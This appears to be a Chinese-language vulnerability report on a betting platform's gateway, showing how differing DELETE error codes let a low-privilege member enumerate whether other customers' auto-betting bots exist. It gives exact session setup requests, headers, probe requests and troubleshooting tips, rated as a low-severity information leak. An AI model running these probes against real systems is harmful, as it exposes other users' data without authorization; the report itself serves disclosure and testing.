# /lgw/betting_bot DELETE 错误码二分 oracle：跨租户枚举他人自动投注机器人存在性

## 前置条件
1. 一个有效的 /wps 会员账号（任意普通零余额会员即可，无需特权账号）。
2. /lgw 网关的会话是内存态，与 /wps token 不自动共享——必须先显式 POST /lgw/sessions 建立。
3. 请求头固定：Merchant: <商户码>、Device: web、Language: zh-CN、X-Gateway-Version: 3、Content-Type: application/json。
4. Authorization 用裸 token（不加 Bearer 前缀）。

## 步骤
### Step1 建立 /lgw 业务层会话
```
POST /lgw/sessions HTTP/1.1
Host: <target>
Merchant: <商户码>
Device: web
Language: zh-CN
X-Gateway-Version: 3
Content-Type: application/json

{"customerName":"<会员名>","customerId":<会员id>,"token":"<REDACTED /wps token>","merchant":"<商户码>"}
```
→ HTTP 200，响应体 0B（空体=建立成功）

### Step2 会话自证（必做，排除 401/0B 的 Filter 层假阴性）
```
GET /lgw/orders/today?page=1&size=10 HTTP/1.1
（五头 + Authorization: <裸 token>）
```
→ 200，33B：{"orders":null,"orderSumTO":null}
（若 401/0B 说明会话未建成功，回 Step1）

### Step3 分叉判据（核心）
```
DELETE /lgw/betting_bot/1?prizeMode=Lott
```
→ HTTP 500，142B：{"success":false,"errorCode":"BETTING_BOT_SETTING_CUSTOMER_MISMATCH","message":"Betting Bot Setting Customer Mismatch. customerId: <自己id>"}
⇒ 记录存在但归属他人

```
DELETE /lgw/betting_bot/2147483646?prizeMode=Lott
```
→ HTTP 500，142B：{"success":false,"errorCode":"BETTING_BOT_SETTING_NOT_FOUND","message":"Lgs Customer Betting Bot Setting not found. bettingBotId: 2147483646"}
⇒ 记录不存在

同端点、同响应长度、同为 handler 内层业务判定，但 errorCode/message 语义完全可分 ⇒ oracle 成立，任意 id 可被二分判定存在性。

### Step4 零副作用对照（定级依据）
```
GET /wps/v2/wallets/balance HTTP/1.1（Authorization: <裸 token>）
```
→ 200，sumBalance/mainWalletBalance/sumCurrentBalance/SAFE_BOX balance 全 0，与操作前基线逐字节一致。
两条 DELETE 均被归属校验拒绝（无任何 success 语义），未越权改写/删除他人 bot → 定级 info-leak/low。

## 失败时常见原因
- prizeMode 只接受 Lott：传其它值（如 ZY）会落 UNKNOWN_ERROR 假阴性，误判成"接口不可达"。
- 跳过 Step1 直接打业务接口：/wps token 不会自动在 /lgw 生效，会 401/0B。
- Authorization 带 Bearer 前缀：该网关只认裸 token。
- 用不存在的 customerId/token 组合建会话：会话建立成功但后续全部走 Filter 层拒绝，记得用 Step2 自证。